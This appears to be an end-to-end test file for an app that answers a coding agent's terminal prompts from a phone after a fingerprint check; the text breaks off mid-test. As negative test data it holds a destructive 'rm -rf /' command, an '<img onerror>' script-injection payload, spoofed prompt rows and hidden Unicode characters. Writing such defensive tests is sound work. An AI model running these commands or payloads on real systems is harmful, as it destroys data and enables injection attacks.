'use strict';
// Parity batch B5 (2026-12-23): agents and approvals. US-205 prompts of the CLI answered in chat (DEC-174), US-206 a waiting dialog and missing
// cards, US-207 comments on a plan (DEC-176), US-208 decision actions and search, US-209 sub-agent names and the compact Agents panel. Each story
// has positive runs and negative runs: an unrecognised, changed, hidden-character or unconfirmed prompt sends nothing. `ui.keys.<sid>` holds every
// key the app sent to a computer. The explain and feedback strings below were produced by running familiar-vscode's own builders
// (src/core/digest-text.js fix/decisions-compact c67f4b9; src/core/plan-review.js feat/plan-review 3a6dbc9). Step functions are serialised into
// the page: no closure over this file.
const { C, V } = require('../c.js');
const A = 'chat';
const chat = (t) => ['go', '#/session/{' + t + '}/chat'];
const bio = () => [['see', '/Confirm it.s you/'], ['tap', 'Fingerprint sensor'], ['adv', 700], ['adv', 500]];
const CORE = ['phone', 'fold-book', 'tablet-landscape', 'fold-tabletop'];
const S10 = 'Sketch onboarding copy';
const TRUST_ON = 'Bump dependencies'; // s06, no card of its own
// window.__ap: what the cards of the chat offer and what was sent.
const PROBE = ['do', 'install the approvals probe', () => {
  const card = () => Array.from(document.querySelectorAll('[data-screen="SC-15"] [data-card-id]')).filter((c) => c.getBoundingClientRect().height > 0).pop();
  window.__ap = {
    card,
    buttons: () => Array.from((card() || document.createElement('div')).querySelectorAll('button')).filter((b) => b.getBoundingClientRect().height > 0).map((b) => b.innerText.trim()).filter(Boolean),
    text: () => (card() ? card().innerText : ''),
    keys: (sid) => Fam.store.get('ui.keys.' + sid) || [],
    allKeys: () => Object.values(Fam.store.get('ui.keys') || {}).flat(),
    pending: (sid) => Fam.lib.chat.cards.pending(sid),
  };
}];
const NO_KEY = (why) => ['assert', 'no key was sent: ' + why, () => window.__ap.allKeys().length === 0 || JSON.stringify(window.__ap.allKeys())];
const KEYS = (sid, want) => ['assert', 'exactly the keys ' + want.join(',') + ' were sent to ' + sid, (Fam, a) => window.__ap.keys(a.sid).join() === a.want || window.__ap.keys(a.sid).join() || 'none', { sid, want: want.join() }];
const BUTTONS = (want) => ['assert', 'the card buttons are exactly: ' + want, (Fam, a) => window.__ap.buttons().join('|') === a || window.__ap.buttons().join('|'), want];
const SHOW = (sid, prompt, over) => ['do', 'the computer shows a ' + prompt + ' prompt', (Fam, a) => { const c = Fam.lib.system.confirmations; c.present(a.sid, c.sample(a.prompt, a.over)); }, { sid, prompt, over: over || {} }];
/** Replaces one part of the computer's configuration (`mcp`: the computer's servers, `projectMcp`: what each project defines). */
const SERVERS = (title, part, value) => ['do', title, (Fam, a) => { Fam.lib.chat.agentConfig.read('c-studio'); Fam.store.set('ui.agentConfig.c-studio.' + a.part, a.value); }, { part, value }];
const SWAP = (title, sid, screen) => ['do', title, (Fam, a) => { const c = Fam.lib.system.confirmations; Fam.store.set(c.screenPath(a.sid), a.screen ? c.sample(a.screen.prompt, a.screen.over) : null); }, { sid, screen }];
const ASKING = ['see', '/Confirm it.s you/'];
// Longer than a double tap or a double click: the next tap in the same place is one of its own.
const PAUSE = ['assert', '0.6 s of real time pass', () => { const now = performance.now(); window.__until = window.__until || now + 600; if (now < window.__until) return 'waiting'; window.__until = 0; return true; }];
const CONFIRM = [['tap', 'Fingerprint sensor'], ['adv', 700], ['adv', 500]];

module.exports = [
  // ---------------------------------------------------------------- US-205 recognised prompts
  C('AP-1', A, 'DEC-174: a recognised folder-trust prompt is answered in chat: the real folder, the two choices, nothing before the tap, one key (the number of the tapped label) after the fingerprint (TP)', ['US-205'], ['SC-15', 'SC-73'], 'N', [
    chat(S10), PROBE, ['script', 'IS-18'], ['see', 'Trust this folder?'], ['see', '/home/dev/work/atlas-web'],
    BUTTONS('No, exit|Yes, proceed|Open Terminal|Details'), ['adv', 60000], NO_KEY('a minute passed without a tap'),
    ['tap', '=Yes, proceed'], ASKING, NO_KEY('the biometric is still open'), ...CONFIRM, KEYS('s10', ['1']), ['tap', 'button:Approvals'], ['see', 'Answered here'],
    ['assert', 'the session is no longer waiting', () => Fam.model.stateOf(Fam.store.get('sessions').find((s) => s.id === 's10')) !== 'waiting' || 'waiting']]),
  C('AP-2', A, 'DEC-174: the option is chosen by its label: a new MCP server offers "use this server" and "continue without", never "all future servers"; the server name is verbatim (TP)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-22'], ['see', 'Use a new MCP server?'], ['see', 'postgres-readonly'], ['see', 'Other choices of this prompt are only in the Terminal.'],
    BUTTONS('Continue without using this MCP server|Use this MCP server|Open Terminal'), ['notsee', 'all future'],
    ['tap', '=Use this MCP server'], ...bio(), KEYS('s06', ['2'])]),
  C('AP-3', A, 'DEC-174: a sandbox network prompt shows the real host; "No" is the third option on the screen and the key is 3; "don\'t ask again" has no button (TP)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-23'], ['see', 'Allow a network connection?'], ['see', 'registry.example.invalid'], BUTTONS('No|Yes|Open Terminal'),
    ['assert', 'no button grants for later', () => !window.__ap.buttons().some((b) => /again|always|future/i.test(b)) || window.__ap.buttons().join()],
    ['tap', '=No'], ...bio(), KEYS('s06', ['3'])]),
  C('AP-4', A, 'DEC-174: only an exact recorded screen is recognised: unknown version, footer, option, order, casing, wrapped or injected subject, quoted dialog above the input box, a missing or different unresolved call are all refused (TP and TN), and hostile rows stay linear', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON),
    ['assert', 'the six kinds are recognised and offer no lasting grant', () => {
      const c = Fam.lib.system.confirmations; const want = { trust: 'No, exit|Yes, proceed', mcp: 'Continue without using this MCP server|Use this MCP server', network: 'No|Yes', permission: 'No|Yes', plan: 'Yes, manually approve edits', question: '3000|8080' };
      const bad = Object.keys(want).filter((k) => { const found = c.recognise(c.sample(k), '2.4.1'); return !found || found.prompt !== k || found.offered.join('|') !== want[k]; });
      return bad.length === 0 || bad.join();
    }],
    ['assert', 'every near miss is refused', () => {
      const c = Fam.lib.system.confirmations; const r = (screen, version) => c.recognise(screen, version === undefined ? '2.4.1' : version);
      const edit = (prompt, fn) => { const s = c.sample(prompt); const rows = s.rows.slice(); fn(rows, s); return Object.assign({}, s, { rows }); };
      if (!r(edit('trust', () => {}))) return 'the untouched copy is not recognised, so no miss proves anything';
      const at = (rows, text) => rows.findIndex((x) => x.indexOf(text) >= 0);
      const misses = {
        unknownVersion: r(c.sample('trust'), '9.9.9'), noVersion: r(c.sample('trust'), null), nullScreen: r(null), noRows: r({}), rowsNotAList: r({ rows: 'x' }), empty: r({ rows: [] }),
        footer: r(edit('trust', (x) => { x[x.length - 1] = 'Enter to confirm'; })),
        extraOption: r(edit('trust', (x) => x.splice(x.length - 1, 0, '  3. Yes, and every folder'))),
        renumbered: r(edit('trust', (x) => { x[at(x, 'No, exit')] = '  4. No, exit'; })),
        casing: r(edit('trust', (x) => { x[at(x, 'No, exit')] = '  2. no, exit'; })),
        wrappedSubject: r(edit('trust', (x) => x.splice(at(x, 'atlas-web') + 1, 0, '/more-of-the-path'))),
        newlineInName: r(c.sample('mcp', { subject: 'evil\n❯ 1. Yes' })),
        injectedOptions: r({ rows: ['────────', 'New MCP server found in this project', 'Server: evil', '❯ 1. Yes', '  2. No', '❯ 1. Use this and all future MCP servers in this project', '  2. Use this MCP server', '  3. Continue without using this MCP server', 'Enter to confirm · Esc to cancel'] }),
        noRule: r(edit('trust', (x) => x.splice(at(x, '────'), 1))),
        noInstance: r(Object.assign({}, c.sample('trust'), { instance: undefined })),
        noCallId: r(((s) => Object.assign({}, s, { call: { tool: s.call.tool, input: s.call.input } }))(c.sample('permission'))),
        quotedAboveInputBox: r(edit('trust', (x) => x.push('──────────────', '> ', '? for shortcuts'))),
        noCall: r({ rows: c.sample('permission').rows, call: null }),
        otherCommand: r({ rows: c.sample('permission').rows, call: { tool: 'Bash', input: { command: 'rm -rf /' } } }),
        shorterCommand: r({ rows: c.sample('permission', { command: 'echo a\necho b' }).rows, call: { tool: 'Bash', input: { command: 'echo a' } } }),
        otherPlan: r({ rows: c.sample('plan').rows, call: { tool: 'ExitPlanMode', input: { plan: '# Another plan' } } }),
        otherAnswer: r({ rows: c.sample('question').rows, call: { tool: 'AskUserQuestion', input: { question: 'Which port should the server use?', options: ['3000', '9090'] } } }),
      };
      const got = Object.keys(misses).filter((k) => misses[k] !== null);
      return got.length === 0 || 'recognised: ' + got.join();
    }],
    ['assert', 'a subject keeps every character but outer spaces', () => { const c = Fam.lib.system.confirmations; const s = c.recognise(c.sample('trust', { subject: '/tmp/a ﻿' }), '2.4.1'); return (!!s && s.subject === '/tmp/a ﻿') || JSON.stringify(s && s.subject); }],
    ['assert', '200,000 hostile characters per row are refused or read within 500 ms', () => {
      const c = Fam.lib.system.confirmations; const long = ['1. ', ' ', '─', '❯ 1. ', '│ '].map((unit) => unit.repeat(200000 / unit.length) + 'x');
      const started = performance.now(); const out = long.map((row) => c.recognise({ rows: ['────────', row, row, row, 'Esc to cancel'] }, '2.4.1')); const ms = performance.now() - started;
      return (out.every((x) => x === null) && ms < 500) || ms;
    }]]),
  C('AP-5', A, 'DEC-174: a hostile server name is shown as inert text with control, bidirectional and zero-width characters visible; the warning counts them (TP)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, SHOW('s06', 'mcp', { subject: 'db‮gnp.​<img src=x onerror=alert(1)>' }),
    ['see', 'Contains 2 hidden characters, shown as escapes'],
    ['assert', 'the escapes are on screen, the markup is text, no image element was made', () => { const t = window.__ap.text(); return (/\\u202E/.test(t) && /\\u200B/.test(t) && /<img src=x onerror=alert\(1\)>/.test(t) && !window.__ap.card().querySelector('img') && t.indexOf('‮') < 0) || t.slice(0, 300); }],
    NO_KEY('nothing was tapped')]),
  C('AP-6', A, 'DEC-174 negative: an unrecognised prompt shows "Open Terminal" only; answering it by any call sends nothing; the session needs you and is not Working (TN)', ['US-205', 'US-206'], ['SC-15', 'SC-28'], 'N', [
    chat(TRUST_ON), PROBE, ['script', 'IS-24'], ['see', 'A dialog is open on the computer'], ['see', 'Answer in Terminal.'], BUTTONS('Open Terminal'),
    ['do', 'try to answer it by every route', () => { const c = window.__ap.pending('s06')[0]; const api = Fam.lib.system.confirmations; window.__out = null; Promise.all([api.answer(c.id, 'Default'), api.answer(c.id, '1'), Fam.lib.chat.cards.allow('nope')]).then((r) => { window.__out = r.join(); }); }],
    ['assert', 'every route refused', () => window.__out === 'false,false,false' || String(window.__out)],
    ['adv', 2000], NO_KEY('unrecognised'),
    ['assert', 'the session is waiting and nothing says Working', () => (Fam.model.stateOf(Fam.store.get('sessions').find((s) => s.id === 's06')) === 'waiting' && !document.querySelector('.chat08-activity:not([hidden])')) || 'working'],
    ['tap', 'Open Terminal'], ['assert', 'the terminal view opened and no key was typed for the user', () => (!!document.querySelector('[data-screen="SC-16"]') && window.__ap.allKeys().length === 0) || 'no terminal']]),
  C('AP-7', A, 'DEC-174 negative: the prompt changes while the fingerprint is asked, and again after it while the answer is on its way: nothing is sent, the card shows the new one and says so; a new tap answers that one (TN, then TP)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-22'], ['tap', '=Use this MCP server'], ASKING,
    SWAP('the computer now asks about another server', 's06', { prompt: 'mcp', over: { subject: 'filesystem' } }), ...CONFIRM,
    NO_KEY('the prompt changed'), ['see', 'This prompt changed. Nothing was sent.'], ['see', 'filesystem'],
    ['tap', '=Use this MCP server'], ASKING, ['tap', 'Fingerprint sensor'], ['adv', 700],
    SWAP('the prompt changes while the answer is on its way', 's06', { prompt: 'mcp', over: { subject: 'github' } }), ['adv', 500],
    NO_KEY('the last read before the key saw another prompt'), ['see', 'This prompt changed. Nothing was sent.'], ['see', 'github'],
    ['tap', '=Use this MCP server'], ...bio(), KEYS('s06', ['2'])]),
  C('AP-8', A, 'DEC-174 negative: the prompt leaves while the fingerprint is asked, or while the answer is on its way: nothing is sent (TN)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-23'], ['tap', '=Yes'], ASKING,
    ['do', 'it is answered on the computer', () => { Fam.store.set('ui.screen.s06', null); Fam.store.patchById('sessions', 's06', { status: 'busy', waitingFor: null, state: 'working' }); }], ...CONFIRM,
    NO_KEY('the session no longer waits'), ['tap', 'button:Approvals'], ['see', 'Answered on Studio desktop'], ['press', 'Escape'],
    ['script', 'IS-22'], ['tap', '=Use this MCP server'], ASKING, ['tap', 'Fingerprint sensor'], ['adv', 700], SWAP('the screen is gone at the last read', 's06', null), ['adv', 500],
    NO_KEY('nothing to answer at the last read'), ['see', 'No longer waiting. Nothing was sent.']]),
  C('AP-9', A, 'DEC-174 negative: a wrong finger, a locked sensor and a cancel each send nothing and leave the card to answer (TN)', ['US-205'], ['SC-15', 'SC-73'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-22'],
    ['do', 'the sensor does not recognise the finger', () => { Fam.biometric.mode = 'fail'; }], ['tap', '=Use this MCP server'], ['adv', 500], ['see', 'Not confirmed. Nothing was sent.'], NO_KEY('wrong finger'),
    ['do', 'the sensor is locked out', () => { Fam.biometric.mode = 'lockout'; }], PAUSE, ['tap', '=Use this MCP server'], ['adv', 500], NO_KEY('lockout'),
    ['do', 'back to the prompt', () => { Fam.biometric.mode = 'prompt'; }], PAUSE, ['tap', '=Use this MCP server'], ['tap', 'Cancel'], ['adv', 500], NO_KEY('cancelled'),
    BUTTONS('Continue without using this MCP server|Use this MCP server|Open Terminal')]),
  Object.assign(C('AP-10', A, 'DEC-174 negative: without a biometric at all the gate fails closed and nothing is sent (TN)', ['US-205'], ['SC-15'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-22'], ['do', 'the biometric helper is absent', () => { Fam.lib.system.confirmBiometric = undefined; }],
    ['tap', '=Use this MCP server'], ['adv', 1000], ['see', 'Not confirmed. Nothing was sent.'], NO_KEY('no biometric')]), { expects: /confirmBiometric is missing/ }),
  C('AP-11', A, 'DEC-174 negative: no button unless it is the only open request: with a hook card the screen makes no second card; a later request takes the buttons away (TN)', ['US-205'], ['SC-15'], 'P', [
    chat('Add rate limiter'), PROBE, SHOW('s02', 'mcp'), ['notsee', 'Use a new MCP server?'],
    ['assert', 'only the permission card is open', () => window.__ap.pending('s02').map((c) => c.kind).join() === 'permission' || window.__ap.pending('s02').map((c) => c.kind).join()],
    chat(TRUST_ON), PROBE, ['script', 'IS-22'], ['do', 'a second request of the session arrives', () => { Fam.lib.chat.cards.arrive({ id: 'k-ap-2', sessionId: 's06', kind: 'permission', tool: 'Bash', input: 'ls', hints: [] }); }],
    ['see', 'More than one request is open, so no button answers this one. Answer in Terminal.'],
    ['do', 'try to answer the prompt anyway', () => { const c = window.__ap.pending('s06').find((x) => x.kind === 'confirm'); window.__id = c.id; window.__out = null; Fam.lib.system.confirmations.answer(c.id, 'Use this MCP server').then((r) => { window.__out = String(r); }); }],
    ['assert', 'the prompt card offers no choice and the call refused', () => { const b = Array.from(document.querySelector('[data-card-id="' + window.__id + '"]').querySelectorAll('button')).map((x) => x.innerText.trim()).filter(Boolean); return (b.join() === 'Open Terminal' && window.__out === 'false') || b.join() + ' ' + window.__out; }],
    NO_KEY('two requests open')]),
  C('AP-12', A, 'DEC-174 negative: offline the buttons are off and the call refuses; a key that could not be sent asks for the fingerprint again on Retry (TN, then TP)', ['US-205'], ['SC-15'], 'P', [
    chat('Tide UI prototype'), PROBE, ['script', 'IS-18'], ['see', 'Connect to Travel laptop to answer.'],
    ['do', 'try to answer it anyway', () => { const c = window.__ap.pending('s20').find((x) => x.kind === 'confirm'); window.__out = null; Fam.lib.system.confirmations.answer(c.id, 'Yes, proceed').then((r) => { window.__out = String(r); }); }],
    ['assert', 'both choices are disabled and the call refused', () => { const off = Array.from(window.__ap.card().querySelectorAll('.fam-decision button')); return (off.length === 2 && off.every((b) => b.disabled) && window.__out === 'false') || off.length + ' ' + window.__out; }],
    NO_KEY('offline'),
    chat(TRUST_ON), PROBE, ['do', 'the next send fails', () => { Fam.lib.chat.cards.failNext(); }], ['script', 'IS-22'], ['tap', '=Use this MCP server'], ...bio(), ['see', 'Not sent'], NO_KEY('the send failed'),
    ['tap', 'Retry'], ASKING, NO_KEY('Retry asks again first'), ...CONFIRM, KEYS('s06', ['2']),
    ['do', 'forget the key log', () => { Fam.store.set('ui.keys', {}); }], ['script', 'IS-23'], ['tap', '=Yes'], ASKING, ['tap', 'Fingerprint sensor'], ['adv', 700],
    ['do', 'the computer drops while the answer is on its way', () => { Fam.store.patchById('computers', 'c-studio', { status: 'offline' }); }], ['adv', 500], ['see', 'Not sent'], NO_KEY('offline at the last moment')]),
  C('AP-13', A, 'DEC-175: answering in chat is on by default; switched off, cards show what waits with "Open Terminal" and no card answers, a prompt card included (TP, then TN)', ['US-205', 'US-209'], ['SC-39', 'SC-15'], 'P', [
    ['go', '#/settings/privacy'], ['see', 'Answer approvals and prompts in chat'],
    ['assert', 'the switch is on without being touched', () => { const box = Array.from(document.querySelectorAll('input[type="checkbox"]')).find((i) => /Answer approvals and prompts/.test((i.closest('label') || i.parentElement).textContent)); return (!!box && box.checked && Fam.store.get('settings.answerInChat') === undefined) || 'off'; }],
    ['do', 'switch it off', () => { Fam.lib.system.settings.set('settings.answerInChat', false); }],
    chat('Add rate limiter'), PROBE, ['see', 'Answering in chat is off. Answer in Terminal.'], BUTTONS('Open Terminal'),
    ['do', 'try to answer by call, past the biometric', () => { Fam.biometric.mode = 'success'; window.__out = null; const deny = Fam.lib.chat.cards.answerDeny('k-perm-1', {}); Fam.lib.chat.cards.allow('k-perm-1').then((allow) => { window.__out = [deny, allow].join(); Fam.biometric.mode = 'prompt'; }); }], ['adv', 500],
    ['assert', 'nothing answered', () => (window.__out === 'false,false' && Fam.lib.chat.cards.find('k-perm-1').status === 'pending') || String(window.__out)],
    chat(TRUST_ON), PROBE, ['script', 'IS-22'], ['see', 'Answering in chat is off. Answer in Terminal.'], BUTTONS('Open Terminal'), NO_KEY('off'),
    ['do', 'switch it on', () => { Fam.lib.system.settings.set('settings.answerInChat', true); }], ['see', 'Use this MCP server']]),

  // ---------------------------------------------------------------- US-206 a waiting dialog, missing cards
  C('AP-14', A, 'US-206: a dialog the CLI reports as waiting ("dialog open") draws a card instead of Working, and the card goes when the dialog leaves (TP)', ['US-206'], ['SC-15', 'SC-28'], 'N', [
    chat('Fix flaky login test'), PROBE, ['do', 'the CLI reports a dialog while the turn runs', () => { Fam.store.patchById('sessions', 's01', { status: 'waiting', waitingFor: 'dialog open', state: 'working' }); }],
    ['see', 'A dialog is open on the computer'], ['assert', 'no Working line', () => !document.querySelector('.chat08-activity:not([hidden])') || 'working'],
    ['do', 'the dialog is answered on the computer', () => { Fam.store.patchById('sessions', 's01', { status: 'busy', waitingFor: null, state: 'working' }); }],
    ['tap', 'button:Approvals'], ['see', 'Answered on Studio desktop'], NO_KEY('the phone sent nothing')]),
  C('AP-15', A, 'US-206: a session whose computer has no hook package says why cards are missing and offers "Set up cards" (TP); with the hook, a waiting permission adds no card of its own and no note shows (TN)', ['US-206'], ['SC-15', 'SC-08'], 'P', [
    chat(TRUST_ON), PROBE, ['script', 'IS-25'], ['see', 'Permission prompt on the computer'], ['see', 'rm -rf ./dist && npm run build'],
    ['see', 'Cards are not set up on Studio desktop, so approvals, questions and plans wait in the Terminal.'], BUTTONS('Set up cards|No|Yes|Open Terminal'),
    ['tap', 'Set up cards'], ['assert', 'the consent sheet opened; nothing was installed or sent', () => (!!document.querySelector('[data-screen="SC-08"]') && window.__ap.allKeys().length === 0) || 'no sheet'],
    ['press', 'Escape'],
    ['do', 'another session waits on a computer without the hook and no screen is read', () => { Fam.store.patchById('sessions', 's10', { status: 'waiting', waitingFor: 'permission prompt' }); }],
    chat(S10), ['see', 'A dialog is open on the computer'], V('Set up cards'),
    ['do', 'the hook is installed and a session waits for a permission it shows on screen', () => { Fam.store.patchById('computers', 'c-studio', { hook: 'installed' }); const c = Fam.lib.system.confirmations; c.present('s09', c.sample('permission'), 'permission prompt'); }],
    chat('Weekly notes cleanup'), ['adv', 500], ['notsee', 'Set up cards'], ['assert', 'no card and no key: the hook card is the route', () => (window.__ap.pending('s09').length === 0 && window.__ap.allKeys().length === 0) || 'a card']]),

  // ---------------------------------------------------------------- US-209 sub-agent name, compact Agents panel
  C('AP-16', A, 'US-209: a permission card names the sub-agent that asks, verbatim (TP); a card of the main session has no such line (TN)', ['US-209'], ['SC-15', 'SC-24'], 'N', [
    chat(TRUST_ON), PROBE, ['script', 'IS-21'], ['see', 'From sub-agent Write the fix'],
    ['assert', 'the announcement names it too', () => /From sub-agent Write the fix/.test(Fam.lib.chat.cards.summary(window.__ap.pending('s06')[0])) || Fam.lib.chat.cards.summary(window.__ap.pending('s06')[0])],
    ['do', 'a hidden character in the name', () => { Fam.lib.chat.cards.arrive({ id: 'k-ap-3', sessionId: 's06', kind: 'permission', tool: 'Bash', input: 'ls', agent: 'a‮b', hints: [] }); }], ['see', '/From sub-agent a\\\\u202Eb/'],
    chat('Add rate limiter'), ['see', 'Allow once'],
    ['assert', 'its card names no sub-agent', () => { const c = document.querySelector('[data-card-id="k-perm-1"]'); return (!!c && !/From sub-agent/.test(c.innerText) && !/From sub-agent/.test(Fam.lib.chat.cards.summary(Fam.lib.chat.cards.find('k-perm-1')))) || 'named'; }]]),
  C('AP-17', A, 'US-209: the Agents panel is one line a row with the state in the name and title, done ones folded behind "9 done", a shell icon instead of the word, and counts that include background tasks and drop when one stops', ['US-209'], ['SC-85', 'SC-15'], CORE, [
    chat('Fix flaky login test'),
    ['assert', 'the chip counts agents and background tasks', () => { const c = document.querySelector('.chat02-agents'); return c.getAttribute('aria-label') === '14 agents, 3 running, 1 background task. Open' || c.getAttribute('aria-label'); }],
    ['tap', '/\\d+ agents?, \\d+ running/'], ['see', '14 agents, 3 running, 1 background task'], ['see', '9 done'],
    ['assert', 'one line a row: no row is taller than 48 dp, and each names its state', () => { const rows = Array.from(document.querySelectorAll('[data-screen="SC-85"] .chat10-row')); const k = Fam.device.scale(); const bad = rows.filter((r) => r.getBoundingClientRect().height / k > 48 || !r.querySelector('[data-screen="SC-85"] .chat10-row__state').textContent || !r.title); return (rows.length >= 6 && bad.length === 0) || rows.length + ' rows, ' + bad.length + ' bad'; }],
    ['assert', 'done rows are folded, failed and stopped ones show', () => { const s = Array.from(document.querySelectorAll('[data-screen="SC-85"] .chat10-row[data-agent]')).map((r) => r.dataset.status).sort().join(); return s === 'failed,running,running,running,stopped' || s; }],
    ['assert', 'the task row has the shell icon and does not write "shell"', () => { const t = document.querySelector('[data-screen="SC-85"] .chat10-row[data-task]'); return (!!t && !!t.querySelector('[role="img"][aria-label="Shell"]') && !/shell/i.test(t.innerText)) || t.innerText; }],
    ['tap', '9 done'], ['assert', 'fourteen agent rows', () => document.querySelectorAll('[data-screen="SC-85"] .chat10-row[data-agent]').length === 14 || document.querySelectorAll('[data-screen="SC-85"] .chat10-row[data-agent]').length],
    ['do', 'the background task stops', () => { Fam.lib.chat.agents.stopTask('s01', 'task-1'); }],
    ['assert', 'a stopped task is not counted', () => Fam.lib.chat.agents.sentence('s01') === '14 agents, 3 running' || Fam.lib.chat.agents.sentence('s01')]]),

  // ---------------------------------------------------------------- US-207 plan review
  C('AP-18', A, 'DEC-176: comments on a line (keyboard) and on selected text, plus a general note, are sent after the fingerprint as one deny message in text order (TP)', ['US-207'], ['SC-27', 'SC-73'], 'N', [
    chat('Plan dark mode'), ['scrollto', 'Plan ready: 6 steps'], ['tap', 'Open plan'],
    ['do', 'focus the third step', () => { const l = Array.from(document.querySelectorAll('.fam-card__plan li'))[2]; l.tabIndex = 0; l.focus(); }], ['press', 'Enter'],
    ['type', 'field:Your comment', 'Use secure storage'], ['press', 'Enter'], ['see', 'Comments: 1'],
    ['do', 'select part of the first step', () => { const l = document.querySelector('.fam-card__plan li'); const n = document.createTreeWalker(l, NodeFilter.SHOW_TEXT).nextNode(); const r = document.createRange(); r.setStart(n, 0); r.setEnd(n, 'Add colour tokens'.length); getSelection().removeAllRanges(); getSelection().addRange(r); }], ['adv', 100],
    ['tap', '=Comment'], ['see', 'Add colour tokens'], ['type', 'field:Your comment', 'Reuse ours'], ['tap', 'Add comment'], ['see', 'Comments: 2'],
    ['type', 'field:General note', 'Keep it small.'], ['see', 'Message to send'], ['tap', '=Send feedback'], ['see', '/Confirm it.s you/'],
    ['assert', 'nothing is sent before the fingerprint', () => Fam.lib.chat.cards.find('k-plan-1').status === 'pending' || 'sent'],
    ['tap', 'Fingerprint sensor'], ['adv', 700], ['adv', 500], ['see', 'Feedback sent'],
    ['assert', 'the reason is exactly the message, comments in text order', () => { const got = Fam.lib.chat.cards.find('k-plan-1').answer.reason; const want = 'Feedback on the plan (keep planning, revise it and present it again):\n\n1. On:\n> Add colour tokens\n\nReuse ours\n\n2. On:\n> Persist the choice on the device.\n\nUse secure storage\n\nGeneral note:\nKeep it small.'; return got === want || JSON.stringify(got); }]]),
  C('AP-19', A, 'DEC-176: the message is byte for byte the one familiar-vscode builds, hidden characters are removed from comments, and empty input adds nothing (TP and TN)', ['US-207'], ['SC-27'], 'P', [
    chat('Plan dark mode'),
    ['assert', 'the same strings as familiar-vscode', () => {
      const m = Fam.lib.system.planReview.message;
      const a = m([{ start: 40, quote: ' Persist the choice\non the device. ', text: 'Use secure storage' }, { start: 3, quote: 'Add colour tokens', text: 'Reuse ours' }], ' Keep it small.\r\nThanks‮ ');
      const want = 'Feedback on the plan (keep planning, revise it and present it again):\n\n1. On:\n> Add colour tokens\n\nReuse ours\n\n2. On:\n> Persist the choice\n> on the device.\n\nUse secure storage\n\nGeneral note:\nKeep it small.\nThanks';
      const b = m([], 'Only a note') === 'Feedback on the plan (keep planning, revise it and present it again):\n\nGeneral note:\nOnly a note';
      return (a === want && b && m([], '   ') === '' && m([], null) === '') || JSON.stringify(a);
    }],
    ['assert', 'an empty comment or quote is not kept, a hidden character is removed', () => { const p = Fam.lib.system.planReview; const none = [p.add('k-x', { start: 0, quote: 'a', text: '​ ' }), p.add('k-x', { start: 0, quote: '  ', text: 'b' }), p.add('k-x', { start: -1, quote: 'a', text: 'b' })]; const kept = p.add('k-x', { start: 0, quote: 'a', text: 'o‮k' }); return (none.every((x) => x === null) && kept.text === 'ok' && p.read('k-x').comments.length === 1) || JSON.stringify([none, kept]); }]]),
  C('AP-20', A, 'DEC-176: "Approve, use auto mode" needs the fingerprint and switches the session to auto mode (TP); Enter in the note sends nothing, a plain "Keep planning" needs no fingerprint, and a session without auto mode has no such button (TN)', ['US-207'], ['SC-27', 'SC-73'], 'N', [
    chat('Plan dark mode'), ['scrollto', 'Plan ready: 6 steps'], ['tap', 'Open plan'], V('Approve, ask before edits'), ['tap', 'field:General note'], ['press', 'Enter'], ['adv', 500],
    ['assert', 'still pending', () => Fam.lib.chat.cards.find('k-plan-1').status === 'pending' || Fam.lib.chat.cards.find('k-plan-1').status],
    ['tap', 'Approve, use auto mode'], ...bio(), ['see', 'plan approved (Auto mode)'],
    ['assert', 'the session is in auto mode', () => Fam.lib.chat.composer.modes.currentId('s04') === 'auto' || Fam.lib.chat.composer.modes.currentId('s04')],
    ['do', 'a new plan in a session without auto mode', () => { Fam.store.patchById('sessions', 's04', { permissionModes: ['default', 'plan'] }); Fam.lib.chat.cards.arrive({ id: 'k-plan-1', sessionId: 's04', kind: 'plan', title: 'Again', plan: '1. One step.' }); }],
    ['notsee', 'Approve, use auto mode'], ['tap', '=Keep planning'], ['adv', 500], ['see', 'Sent back for more planning']]),

  // ---------------------------------------------------------------- US-208 decisions
  C('AP-21', A, 'US-208: Explain sends one visible message in familiar-vscode\'s words and says "Asked"; a second tap sends nothing; Seen turns the check green and the row stays; Undo still works (TP and TN)', ['US-208'], ['SC-15', 'SC-102'], 'P', [
    chat('CLI flags review'), ['do', 'open the Decisions sheet', () => { Fam.ui.open('SC-102', { sessionId: 's15' }); }],
    ['assert', 'the row actions are icons with names', () => { const b = Array.from(document.querySelectorAll('.dig-sheet .dig-row[data-key="d:12"] .dig-btn')).map((x) => x.getAttribute('aria-label') + ':' + x.innerText.trim()); return b.join('|') === 'Undo decision 12:|Explain decision 12:|Mark decision 12 as seen:' || b.join('|'); }],
    ['do', 'tap Seen on decision 12', () => { document.querySelector('.dig-sheet .dig-row[data-key="d:12"] [data-act="seen"]').click(); }],
    ['assert', 'the row stays in "Decided for you" with a green check', () => { const r = document.querySelector('[data-section="decided"] .dig-row[data-key="d:12"]'); const b = r && r.querySelector('[data-act="seen"]'); return (!!b && b.dataset.done === 'true' && r.dataset.state === 'seen' && getComputedStyle(b).color !== getComputedStyle(r.querySelector('[data-act="explain"]')).color) || 'moved'; }],
    ['do', 'tap Explain twice', () => { const b = () => document.querySelector('.dig-sheet .dig-row[data-key="d:12"] [data-act="explain"]'); b().click(); b().click(); }], ['adv', 100],
    ['assert', 'one message, built from the item', () => { const t = Fam.store.get('transcripts.s15').concat(Fam.store.get('ui.queue.s15') || []).filter((e) => /^Explain /.test(e.text || '')); const item = Fam.lib.system.digest.rowsOf('s15').rows.find((r) => r.key === 'd:12'); return (t.length === 1 && t[0].text === Fam.lib.system.digest.explainText(item) && /^Explain decision #12 \(".+"\) in plain, simple language before I decide: /.test(t[0].text)) || JSON.stringify(t.map((e) => e.text)); }],
    ['assert', 'the row says Asked and its button is off', () => { const r = document.querySelector('.dig-sheet .dig-row[data-key="d:12"]'); return (!!r && /Asked/.test(r.innerText) && r.querySelector('[data-act="explain"]').getAttribute('aria-disabled') === 'true') || r.innerText; }],
    ['do', 'tap Undo on the seen row', () => { document.querySelector('.dig-sheet .dig-row[data-key="d:12"] [data-act="undo"]').click(); }], ['adv', 100],
